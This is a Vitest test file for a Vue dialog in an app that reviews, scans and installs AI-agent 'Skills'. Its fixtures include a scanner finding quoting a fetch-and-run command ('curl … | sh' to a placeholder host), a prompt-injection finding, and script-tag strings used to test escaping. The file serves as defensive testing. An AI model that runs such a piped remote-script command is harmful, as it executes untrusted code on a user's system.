import { describe, expect, it, vi, beforeAll, afterAll } from 'vitest'
import { computed, createSSRApp, h, ref, shallowRef } from 'vue'
import { renderToString } from '@vue/server-renderer'
import ActionPlanDialog from '../../app/components/actions/ActionPlanDialog.vue'
import type { ActionPreview } from '../../shared/types/pitbox'

beforeAll(() => { vi.stubGlobal('ref', ref); vi.stubGlobal('computed', computed); vi.stubGlobal('useLazyFetch', () => ({ data: ref({ skills: [{ name: 'alpha', version: '0.1.1', lifecycle: 'active', description: 'Alpha skill' }] }) })) })
afterAll(() => vi.unstubAllGlobals())

// Nuxt UI components are not resolvable in plain vitest; render their slots only.
const stub = (props: string[] = []) => ({ props, setup: (p: Record<string, unknown>, { slots }: { slots: Record<string, () => unknown> }) => () => h('div', [p.title, p.description, p.label, slots.default?.(), slots.description?.(), slots.body?.(), slots.footer?.()]) })
const stubs = { UModal: stub(['title', 'description']), UButton: { props: ['label', 'disabled'], setup: (p: { label?: string, disabled?: boolean }) => () => h('button', { disabled: p.disabled }, p.label) }, UIcon: stub(), UAlert: stub(['title']), UTooltip: stub(), UBadge: stub() }

const plan: ActionPreview = { plan: [{ type: 'activate', name: 'demo-skill' }], warnings: [], plan_ref: 'a'.repeat(64), intent: { kind: 'activate', name: 'demo-skill' } }

async function render(state: { phase: string, plan: ActionPreview | null, receipt: unknown, error: string, context?: Partial<ActionPreview> }) {
  const action = { phase: shallowRef(state.phase), plan: shallowRef(state.plan), receipt: shallowRef(state.receipt), error: shallowRef(state.error), context: shallowRef(state.context || null), cancel() {}, execute() {} }
  const app = createSSRApp(ActionPlanDialog, { action, embedded: 'embedded' in state && !!state.embedded })
  for (const [name, component] of Object.entries(stubs)) app.component(name, component)
  return renderToString(app)
}

describe('ActionPlanDialog', () => {
  it('offers a reviewed rollout only for the targets installed before an edit', async () => {
    const receipt = { actions: [{ type: 'edit', target: 'demo', result: 'updated' }], warnings: [], errors: [], data: { installed_targets: ['pi', 'legacy-claude-code'] } }
    const html = await render({ phase: 'finished', plan: null, receipt, error: '', context: { intent: { kind: 'edit', name: 'demo', file: 'SKILL.md', content: '# Edited' } } })
    expect(html).toContain('Update it in the agents where it is installed?')
    expect(html).toContain('Yes, review agent updates');expect(html).not.toContain('legacy-claude-code')
    const empty = await render({ phase: 'finished', plan: null, receipt: { ...receipt, data: { installed_targets: [] } }, error: '', context: { intent: { kind: 'editDescription', name: 'demo', description: 'Trigger' } } })
    expect(empty).not.toContain('Update it in the agents where it is installed?')
  })
  it('reviews adopt-all counts, skipped reasons and the untouched-installations promise', async () => {
    const html = await render({ phase: 'ready', plan: { ...plan, intent: { kind: 'adoptAll' }, adoption: { adoptable: 2, skipped: [{ name: 'conflict', reason: 'divergent-copies' }, { name: 'known', reason: 'already-governed' }], remaining: 1 } }, receipt: null, error: '' })
    for (const text of ['2 Skills will be added to Inbox', 'Installed files stay untouched', 'Installed copies differ; choose one in Installations', 'Already in your workspace', '1 more Skills remain']) expect(html).toContain(text)
  })
  it('shows the review title, plan entry and confirm button when ready', async () => {
    const html = await render({ phase: 'ready', plan, receipt: null, error: '' })
    expect(html).toContain('Review activation')
    expect(html).toContain('demo-skill')
    expect(html).toContain('Confirm changes')
  })
  it('shows the result title and counts once finished', async () => {
    const receipt = { actions: [{ name: 'demo-skill', result: 'ok' }], warnings: [], errors: [] }
    const html = await render({ phase: 'finished', plan: null, receipt, error: '', context: plan })
    expect(html).toContain('Activation results')
    expect(html).not.toContain('Only the reviewed changes are authorized')
    expect(html).toContain('1 result ')
    expect(html).not.toContain('1 results')
    expect(html).not.toContain('Confirm changes')
  })
  it('shows CLI verbs, detail, nested steps, invocation and requested mode without hiding absent destinations', async () => {
    const preview = { ...plan, plan: [
      { type: 'deinstall', target: 'demo -> codex', detail: 'Remove the verified copy' },
      { type: 'lifecycle', target: 'demo', detail: 'active -> inbox after verified removal' },
      { name: 'demo', steps: [{ type: 'install', target: 'codex' }] },
      { type: 'already-absent', target: 'demo -> cursor' }
    ], requested_mode: 'copy', invocation: ['npx', 'skills@1.5.25', 'add', 'demo'] }
    const html = await render({ phase: 'ready', plan: preview, receipt: null, error: '' })
    for (const text of ['deinstall', 'Remove the verified copy', 'active -&gt; inbox after verified removal', 'install', 'already-absent', 'Requested mode: copy', 'npx skills@1.5.25 add demo']) expect(html).toContain(text)
  })

  it('repeats the current scan findings above the activation plan and in the receipt', async () => {
    const scanned: any = { summary: { high: 1, medium: 0, low: 0 }, findings: [{ severity: 'high', rule: 'shell-pipe', message: 'curl https://example.invalid/x.sh | sh', file: 'skills/inbox/demo/scripts/setup.sh', line: 2 }] }
    const review = await render({ phase: 'ready', plan: { ...plan, scan: scanned }, receipt: null, error: '' })
    expect(review).toContain('1 high finding')
    expect(review).toContain('high · shell-pipe · skills/inbox/demo/scripts/setup.sh:2')
    expect(review).toContain('curl https://example.invalid/x.sh | sh')
    expect(review.indexOf('1 high finding')).toBeLessThan(review.indexOf('Confirm changes'))
    const receipt = { actions: [{ type: 'activate', target: 'demo', result: 'active' }], warnings: [], errors: [] }
    const finished = await render({ phase: 'finished', plan: null, receipt, error: '', context: { scan: scanned } })
    expect(finished).toContain('Activated with 1 high finding')
    const clean = await render({ phase: 'finished', plan: null, receipt, error: '', context: { scan: { summary: { high: 0, medium: 0, low: 0 }, findings: [] } } })
    expect(clean).toContain('Activated with 0 high findings')
  })

  it('shows no scan block when the activation preview carries no scan', async () => {
    const html = await render({ phase: 'ready', plan, receipt: null, error: '' })
    expect(html).toContain('Confirm changes')
    expect(html).not.toContain('finding')
  })
})

it('summarizes Pack plans and lists members before optional raw Details', async () => {
  const preview: ActionPreview = { ...plan, intent: { kind: 'packCreate', name: 'team-review', members: ['alpha', 'beta', 'gamma'] }, plan: [{ type: 'pack-create', target: 'team-review', pack: { members: ['alpha', 'beta', 'gamma'] } }] }
  const html = await render({ phase: 'ready', plan: preview, receipt: null, error: '' })
  const readable = html.replace(/<details[\s\S]*?<\/details>/g, '')
  expect(readable).toContain('Create Pack team-review with 3 Skills')
  for (const member of ['alpha', 'beta', 'gamma']) expect(readable).toContain(member)
  expect(readable).not.toContain('pack-create')
  expect(html).toContain('>Details<')
  expect(html).toContain('&quot;type&quot;: &quot;pack-create&quot;')
})

it('offers a separate reviewed restoration after activation, never after a failed activation', async () => {
  const context = { ...plan, previous_targets: ['codex', 'claude-code'] }
  const receipt = { actions: [{ type: 'activate', target: 'demo-skill', result: 'active' }], warnings: [], errors: [] }
  const html = await render({ phase: 'finished', plan: null, receipt, error: '', context })
  expect(html).toContain('Restore previous agents')
  expect(html).toContain('aria-label="Codex"')
  expect(html).toContain('aria-label="Claude Code"')
  const failed = await render({ phase: 'finished', plan: null, receipt: { ...receipt, actions: [] }, error: '', context })
  expect(failed).not.toContain('Restore previous agents')
})

it.each([
  ['inbox', 'Inbox', 'info'],
  ['off', 'Off', 'warning'],
  ['active', 'Active', 'success'],
  ['deprecated', 'Retired', 'error'],
])('uses the shared lifecycle badge for the %s result', async (result, label, color) => {
  const html = await render({ phase: 'finished', plan: null, error: '', receipt: { actions: [{ type: 'lifecycle', target: 'demo', result }], warnings: [], errors: [] } })
  const visible = html.replace(/<!--.*?-->|<details[\s\S]*?<\/details>/g, '')
  expect(visible).toMatch(new RegExp(`data-testid="lifecycle-badge"[^>]*color="${color}"[^>]*>${label}<`))
})

it('shows honest progress in the footer and a red deletion confirmation', async () => {
  const ingest = await render({ phase: 'previewing', plan: null, receipt: null, error: '', context: { intent: { kind: 'ingest', source: 'https://github.com/example/repo' } } })
  expect(ingest).toContain('Downloading, unpacking and scanning the source')
  const executing = await render({ phase: 'executing', plan, receipt: null, error: '' })
  expect(executing).toContain('Applying changes')
  expect(executing).toContain('Wait until Pitbox finished applying the change')
  expect(executing).not.toContain('Applying changes and verifying the result')
  const deleting = await render({ phase: 'ready', plan: { ...plan, intent: { kind: 'packDelete', name: 'demo' } }, receipt: null, error: '' })
  expect(deleting).toContain('Confirm deletion')
})

it('offers installation and repository export after a Pack save', async () => {
  const html = await render({ phase: 'finished', plan: null, receipt: { actions: [], errors: [], warnings: [] }, error: '', context: { intent: { kind: 'packCreate', name: 'team-review', members: ['alpha'] } } })
  expect(html).toContain('Install this Pack in agents')
  expect(html).toContain('Share as repository')
})

it('reviews keeping an installed copy and links its successful receipt to Manage in agents', async () => {
  const context: ActionPreview = { ...plan, intent: { kind: 'keepInstalled', name: 'demo-skill', path: '/installed/demo-skill' } }
  const ready = await render({ phase: 'ready', plan: context, receipt: null, error: '' })
  expect(ready).toContain('Review installed version')
  const receipt = { actions: [{ type: 'update', target: 'demo-skill', result: 'updated' }], warnings: [], errors: [] }
  const html = await render({ phase: 'finished', plan: null, receipt, error: '', context })
  expect(html).toContain('The other installed copies are now older')
  expect(html).toContain('Manage in agents')
  expect(html).toContain('/skills/demo-skill?manage=1')
  const failed = await render({ phase: 'finished', plan: null, receipt: { ...receipt, actions: [], errors: [{ message: 'Failed' }] }, error: '', context })
  expect(failed).not.toContain('The other installed copies are now older')
})

it('embedded review and result use no second modal', async () => {
  const ready = await render({ phase: 'ready', plan, receipt: null, error: '', embedded: true } as any)
  expect(ready).toContain('<section')
  expect(ready).toContain('Review activation')
  expect(ready).toContain('Back')
  expect(ready).not.toContain('dismissible=')
  const finished = await render({ phase: 'finished', plan: null, receipt: { actions: [], errors: [], warnings: [] }, error: '', context: plan, embedded: true } as any)
  expect(finished).toContain('Activation results')
  expect(finished).not.toContain('Confirm changes')
  expect(finished).not.toContain('dismissible=')
})

it('shows coloured scan findings in ingest and request approval reviews', async () => {
  const scan = { summary: { high: 0, medium: 1, low: 1 }, findings: [
    { severity: 'medium', rule: 'script', file: 'setup.sh', line: 1, excerpt: 'Review script' },
    { severity: 'low', rule: 'link', file: 'SKILL.md', line: 2, message: 'Review link' }
  ] }
  for (const intent of [{ kind: 'ingest', source: 'ingest/raw/demo.skill' }, { kind: 'requestDecision', id: 'example', decision: 'approve' }]) {
    const html = await render({ phase: 'ready', plan: { ...plan, intent, plan: [{ target: 'demo', scan }] } as ActionPreview, receipt: null, error: '' })
    for (const text of ['1 medium', '1 low', '1 medium, 1 low hidden']) expect(html).toContain(text)
  }
})

it('colours nested bundle scans without treating Pack member names as plan rows', async () => {
  const scan = { summary: { high: 0, medium: 0, low: 1 }, findings: [{ severity: 'low', rule: 'link', file: 'SKILL.md', line: 1, excerpt: 'Nested finding' }] }
  const html = await render({ phase: 'ready', plan: { ...plan, intent: { kind: 'ingest', source: 'ingest/raw/demo.skill' }, plan: [
    { type: 'ingest', target: 'bundle', members: [{ name: 'child', scan }] },
    { type: 'packCreate', pack: { members: ['alpha'] }, members: ['alpha'] }
  ] } as ActionPreview, receipt: null, error: '' })
  expect(html).toContain('Nested finding')
  expect(html.match(/class="review-item"/g)).toHaveLength(2)
})

it('embedded edit review shows diff and scan once, and its result offers installed-target rollout', async () => {
  const intent = { kind: 'edit', name: 'demo', file: 'SKILL.md', content: '# Changed' } as const
  const scan = { summary: { high: 0, medium: 0, low: 1 }, findings: [{ severity: 'low', rule: 'link', message: 'Inspect changed link', file: 'SKILL.md', line: 1 }] }
  const ready = await render({ phase: 'ready', plan: { ...plan, intent, plan: [{ from_version: '1.0.0', to_version: '1.0.1', lifecycle: 'active', scan, diff: { files: [{ path: 'SKILL.md', status: 'changed', hunks: ['+ changed text'] }] } }] }, receipt: null, error: '', embedded: true } as any)
  expect(ready).toContain('Version 1.0.0 to 1.0.1')
  expect(ready).toContain('changed text')
  expect(ready.match(/Inspect changed link/g)).toHaveLength(1) // Lower finding stays hidden; raw plan details remain available.
  expect(ready).toContain('Back')
  expect(ready).not.toContain('dismissible=')
  const result = await render({ phase: 'finished', plan: null, receipt: { actions: [], warnings: [], errors: [], data: { installed_targets: ['pi'] } }, context: { intent }, error: '', embedded: true } as any)
  expect(result).toContain('Yes, review agent updates')
  expect(result).not.toContain('dismissible=')
})

it('uses the shared coloured diff and omits absent registry version/lifecycle metadata', async () => {
  const html = await render({ phase: 'ready', receipt: null, error: '', plan: { ...plan,
    intent: { kind: 'edit', name: 'demo', file: 'SKILL.md', content: 'new' },
    plan: [
      { from_version: '1.0.0', to_version: '1.0.1', lifecycle: 'active', diff: { files: [{ path: 'SKILL.md', status: 'changed', hunks: ['@@ -1 +1 @@\n-old <script>\n+new'] }] } },
      { type: 'write', target: 'registry/skills.yaml' }
    ] } })
  const visible = html.replace(/<details[\s\S]*?<\/details>/g, '')
  for (const value of ['File differences', 'diff-removed', 'diff-added', 'diff-context', 'Version 1.0.0 to 1.0.1', '&lt;script&gt;']) expect(visible).toContain(value)
  expect(visible).not.toContain('Version  to .')
  expect(visible).not.toContain('Lifecycle: .')
  expect(visible).not.toContain('<script>')
})

it.each([false, true])('shows execute warnings and a copyable rebuild command in embedded=%s receipts', async embedded => {
  const receipt = {
    actions: [{ type: 'edit', target: 'demo', result: 'updated' }], errors: [],
    warnings: [
      { type: 'projection-refresh-failed', message: 'Skill saved; derived overview needs repair. Run pitbox registry build --yes.' },
      { type: 'other-warning', message: '<script>unsafe()</script>' },
      'Plain command warning'
    ]
  }
  const html = await render({ phase: 'finished', plan: null, receipt, error: '', embedded } as any)
  expect(html).toContain('3 warnings')
  expect(html).toContain('Skill saved; derived overview needs repair.')
  expect(html).toMatch(/<code class="sb-code break-all"[^>]*>pitbox registry build --yes<\/code>/)
  expect(html).toContain('Copy recovery command')
  expect(html).toContain('Plain command warning')
  expect(html).toContain('&lt;script&gt;unsafe()&lt;/script&gt;')
  expect(html).not.toContain('<script>unsafe()')
})

it.each([
  [{ kind: 'activate', name: 'demo' }, 'Some Skills were activated', 'Active'],
  [{ kind: 'sync', names: ['demo', 'other'], targets: ['pi'] }, 'Some installations completed', 'Done'],
  [{ kind: 'unsync', name: 'demo', target: 'pi' }, 'Some removals completed', 'Done'],
  [{ kind: 'deactivate', names: ['demo', 'other'] }, 'Some Skills were turned off', 'Done']
] as const)('summarizes mixed results for %o', async (intent, summary, label) => {
  const error = { skill: 'other', code: 'plan-stale', message: 'This Skill changed.', hint: 'Review it again.' }
  const receipt = {
    actions: [], warnings: [], errors: [error],
    data: { items: [{ skill: 'demo', status: 'succeeded' }, { skill: error.skill, status: 'failed', error }] }
  }
  const html = await render({ phase: 'finished', plan: null, receipt, error: '', context: { intent: intent as ActionPreview['intent'] } })
  expect(html).toContain(summary)
  expect(html).toContain('1 needs attention')
  expect(html).toContain(label)
  expect(html).toContain('Needs attention')
})

it.each([
  [['succeeded', 'succeeded'], 'All installations completed'],
  [['failed', 'skipped'], 'No installations completed. 2 need attention.'],
  [['succeeded', 'skipped'], 'Some installations completed. 1 needs attention.']
])('summarizes sync outcomes %j without relying on top-level errors', async (statuses, summary) => {
  const receipt = {
    actions: [], warnings: [], errors: [],
    data: { items: statuses.map((status, i) => ({ skill: `fixture-${i}`, status })) }
  }
  const html = await render({ phase: 'finished', plan: null, receipt, error: '', context: { intent: { kind: 'sync', names: ['fixture-0', 'fixture-1'], targets: ['pi'] } } })
  expect(html).toContain(summary)
})

it('groups scan warnings by affected Skill and keeps details below the aligned result columns', async () => {
  const error = { message: 'The copy is missing.', hint: 'Check Installations.', code: 'sync-batch-failed' }
  const receipt = {
    actions: [], errors: [],
    warnings: ['alpha', 'beta', 'alpha'].map(skill => ({ type: 'scan-missing', skill, message: skill + ': never scanned, run pitbox scan before sync.' })),
    data: { items: [
      { skill: 'alpha', target: 'pi', status: 'succeeded' },
      { skill: 'beta', target: 'pi', status: 'failed', error },
      { skill: 'clean', target: 'pi', status: 'succeeded' }
    ] }
  }
  const html = await render({ phase: 'finished', plan: null, receipt, error: '' })
  expect.soft(html.match(/have no security scan yet/g)).toHaveLength(1)
  expect.soft(html).toContain('alpha, beta have no security scan yet. Scan them before the next installation.')
  expect.soft(html).not.toContain('pitbox scan')
  expect.soft(html.match(/grid-cols-subgrid/g)).toHaveLength(3)
  expect.soft(html.match(/col-start-2/g)).toHaveLength(3)
  expect.soft(html).toMatch(/<dl[^>]+class="[^"]*col-span-full[^"]*pl-4/)
  expect.soft(html).toContain('gap-y-3')
})

it('lists a fully blocked named activation and disables confirmation', async () => {
  const skill = 'blocked-skill'
  const html = await render({
    phase: 'ready', receipt: null, error: '',
    plan: { ...plan, intent: { kind: 'activateBatch', names: [skill] }, plan: [], blocked: true,
      items: [{ skill, status: 'skipped', error: { code: 'scan-high', message: 'High findings lack approval.', hint: 'Review the findings.' } }] }
  })
  expect(html).toContain(skill)
  expect(html).toContain('High findings lack approval.')
  expect(html).toContain('Review the risks to continue')
  expect(html).toContain('data-testid="risk-offer"')
  expect(html).toContain('Review the risks')
  expect(html).not.toContain('Review ready')
  expect(html).not.toContain('Activate 0 Skills')
})

it('offers the risk review from a single Skill activation instead of an empty confirmation', async () => {
  const html = await render({
    phase: 'ready', receipt: null, error: '',
    plan: { ...plan, intent: { kind: 'activate', name: 'ads' }, plan: [],
      items: [{ skill: 'ads', status: 'skipped', error: { code: 'scan-high', message: 'High findings lack approval for these files.', hint: 'Review the findings.' } }] }
  })
  expect(html).toContain('data-testid="risk-offer"')
  expect(html).toContain('Review the risks to continue')
  expect(html).not.toContain('Confirm changes')
  expect(html).not.toContain('Review ready')
})

it('lists each High finding before the owner accepts the risk and activates', async () => {
  const html = await render({
    phase: 'ready', receipt: null, error: '',
    plan: { ...plan, intent: { kind: 'activateBatch', names: ['ads', 'clean'], acceptFindings: true }, items: [], plan: [
      { type: 'activate', target: 'ads', accept_findings: true, scan: { summary: { high: 1, medium: 0, low: 0 }, findings: [{ rule: 'prompt-injection', severity: 'high', file: 'references/audit-guardrails.md', line: 77 }] } },
      { type: 'activate', target: 'clean' }
    ] }
  })
  expect(html).toContain('data-testid="risk-accept"')
  expect(html).toContain('Are you sure you want to accept these risks?')
  // Plan 0.1.1: the record names the channel, not the person (trust model).
  expect(html).toContain('came through this app; it cannot show who clicked')
  expect(html).toContain('Instructions overriding agent rules')
  expect(html).toContain('references/audit-guardrails.md:77')
  expect(html).toContain('could make an agent ignore its rules')
  expect(html).toContain('Accept risks and activate 2 Skills')
  expect(html).not.toContain('data-testid="risk-offer"')
})

it('offers the bundle root for a selected bundle member and re-reviews it on Yes', async () => {
  const previews: unknown[] = []
  const action = {
    phase: shallowRef('ready'), receipt: shallowRef(null), error: shallowRef(''), context: shallowRef(null), cancel() {}, execute() {},
    preview: (intent: unknown) => { previews.push(intent) },
    plan: shallowRef({ ...plan, intent: { kind: 'activateBatch', names: ['accessibility-compliance', 'other'] }, plan: [], blocked: true,
      items: [{ skill: 'accessibility-compliance', status: 'failed', error: { code: 'bundle-member', message: 'accessibility-compliance is part of the bundle a11y-kit; a bundle activates as a whole.', hint: 'Activate a11y-kit to activate all 4 Skills of the bundle together.', bundle_root: 'a11y-kit', bundle_size: 4 } }] })
  }
  const app = createSSRApp(ActionPlanDialog, { action })
  for (const [name, component] of Object.entries(stubs)) app.component(name, component)
  const html = await renderToString(app)
  expect(html).toMatch(/is part of the bundle <strong[^>]*>a11y-kit<\/strong>/)
  expect(html).toContain('(4 Skills)')
  expect(html).toContain('Yes, review the bundle')
  expect(html).toContain('Choose the bundle to continue')
  expect(html).not.toContain('Review ready')
  expect(html).not.toContain('Activate 0 Skills')
})

it('offers Install in agents only after an activation succeeded', async () => {
  const context: ActionPreview = { ...plan, intent: { kind: 'activateBatch', names: ['demo-skill'] } }
  const state = { phase: 'finished', plan: null, error: '', context }
  const receipt = { actions: [], warnings: [], errors: [], data: { next: 'Activation does not install. Next: pitbox sync-all' } }
  expect(await render({ ...state, receipt })).not.toContain('Install in agents')
  const completed = await render({ ...state, receipt: { ...receipt, actions: [{ type: 'activate', target: 'demo-skill', result: 'active' }] } })
  expect(completed).toContain('Install in agents')
  expect(completed).toContain('1 Skill is active')
  expect(completed).not.toContain('pitbox sync-all')
})
